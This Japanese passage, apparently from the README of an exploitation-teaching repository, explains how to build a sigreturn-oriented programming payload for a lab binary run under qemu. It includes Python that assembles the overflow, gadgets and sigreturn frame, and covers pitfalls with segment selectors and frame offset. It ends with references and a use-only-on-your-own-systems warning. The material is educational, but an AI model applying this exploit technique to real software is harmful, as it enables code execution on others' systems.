**1. `cs`/`ss` を入れないと qemu 本体が落ちる。** pwntools の `SigreturnFrame` は `cs`/`ss` を 0 のままにするので、自分でバイトを置く（`0x33` / `0x2b`）。0 のままだと `restore_sigcontext()` → `cpu_x86_load_seg(R_SS, 3)` → `helper_load_seg()` が `#GP`(13) を上げ、`cpu_loop_exit_restore()` が syscall ハンドラの途中で longjmp して `g_assert(cpu == current_cpu)` に当たる。

```console
$ /usr/bin/python3 - <<'EOF'      # payload を作る（264 バイトのあとに frame を置く）
from levels_x64.lv14_srop import build_frame, find_gadgets
from levels_x64.common import flat_arch, p64, binary
from pwn import ELF
elf = ELF(binary("hello_srop"), checksec=False)
pop_rax, syscall = find_gadgets(elf)
frame = build_frame(syscall)
open("payload","wb").write(flat_arch(b"A"*264, p64(pop_rax), p64(15), p64(syscall), frame[8:]))
EOF
$ qemu-x86_64 -L /usr/x86_64-linux-gnu ./x64/hello_srop < payload   # cs=0, ss=0 のフレーム
# ↑ `-L` を忘れると libc が見つからず rc=255 で、主眼の assertion に届かない（実測）
ERROR:accel/tcg/cpu-exec.c:515:cpu_exec_longjmp_cleanup:
  assertion failed: (cpu == current_cpu)
Aborted
```

**2. フレームが 8 バイトずれる。** `rt_sigreturn` は `rsp - 8` をフレーム先頭とみなすので、`syscall` ガジェットの 8 バイトのスロットそのものがフレームの先頭（pretcode 枠）になる。`p64(syscall) + bytes(frame)` と並べると `frame` が 8 バイト後ろにずれ、qemu はその手前を読む（`sc->cs` に無関係な値が入る）。`p64(syscall) + bytes(frame)[8:]` が正しい。pwntools の `SigreturnFrame` は `ucontext` から始まる 248 バイトなので、この 8 バイトぶんを自分で足す必要がある。

qemu 側は `linux-user/i386/signal.c` の `restore_sigcontext()` を「現在の CS/SS と一致しないセレクタは badframe（= ゲストに SIGSEGV）」に直すパッチで確認した（`~/GitHub/qemu`、fork の `sigreturn-segv` ブランチ）。実測はこう。

```text
system(qemu 10.2.1)  正しいフレーム  rc=42   不正フレーム  rc=-6  assertion
自前ビルド+パッチ    正しいフレーム  rc=42   不正フレーム  rc=-11（SIGSEGV、qemu は無事）
```

つまり **SROP の教材は qemu 越しでも作れる**。ただし「qemu が落ちる＝自分のフレームが間違っている」というサインでもあるので、落ちたときはまず `cs`/`ss` とフレーム位置を疑う。

## 参考リンク

- [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html) / [CWE-120: Buffer Copy without Checking Size of Input](https://cwe.mitre.org/data/definitions/120.html) / [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- [CWE-676: Use of Potentially Dangerous Function](https://cwe.mitre.org/data/definitions/676.html) / [CWE-129: Improper Validation of Array Index](https://cwe.mitre.org/data/definitions/129.html)
- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html) / [CWE-125: Out-of-bounds Read](https://cwe.mitre.org/data/definitions/125.html) / [CWE-123: Write-what-where Condition](https://cwe.mitre.org/data/definitions/123.html)
- [pwntools](https://docs.pwntools.com/)
- [ROPgadget](https://github.com/JonathanSalwan/ROPgadget) / [ropper](https://github.com/sashs/Ropper)
- [pwndbg](https://github.com/pwndbg/pwndbg) — GDB 拡張
- 歴史・一次資料: [RFC 1135 — The Helminthiasis of the Internet（Morris Worm, 1989）](https://www.rfc-editor.org/rfc/rfc1135) / [PaX（Wikipedia）](https://en.wikipedia.org/wiki/PaX)
- 原典・手法論文: [Smashing the Stack for Fun and Profit（Aleph One, Phrack 49, 1996）](https://phrack.org/issues/49/14.html) / [The advanced return-into-lib(c) exploits: PaX case study（Nergal, Phrack 58 §5, 2001）](https://phrack.org/issues/58/4.html)
- 原典・学術論文: Bosman & Bos, *Framing Signals — A Return to Portable Shellcode*（IEEE S&P 2014, DOI `10.1109/SP.2014.23`） / Shacham, *The Geometry of Innocent Flesh on the Bone*（ACM CCS 2007） / Bittau et al., *Hacking Blind*（IEEE S&P 2014）
- CVE 事例: [Code Red（CVE-2001-0500）](https://nvd.nist.gov/vuln/detail/CVE-2001-0500) / [SQL Slammer（CVE-2002-0649）](https://nvd.nist.gov/vuln/detail/CVE-2002-0649) / [Blaster（CVE-2003-0352）](https://nvd.nist.gov/vuln/detail/CVE-2003-0352) / [Sasser（CVE-2003-0533）](https://nvd.nist.gov/vuln/detail/CVE-2003-0533) / [wu-ftpd format string（CVE-2000-0573）](https://nvd.nist.gov/vuln/detail/CVE-2000-0573)
- 歴史: [Control-flow integrity（Wikipedia）](https://en.wikipedia.org/wiki/Control-flow_integrity) — Windows CFG/CET・ARM BTI/PAC など近代の制御フロー対策
- 歴史: [Architecture of Windows NT（Wikipedia）](https://en.wikipedia.org/wiki/Architecture_of_Windows_NT) — DOS 系から独立した NT カーネルの設計
- 歴史: [Darwin / XNU（Wikipedia）](https://en.wikipedia.org/wiki/XNU) — Classic Mac OS から刷新された macOS の Unix ベース基盤

> ⚠️ **【再掲】** 本リポジトリの手法は、自分が所有・管理する環境での学習・検証に限って使用してください。
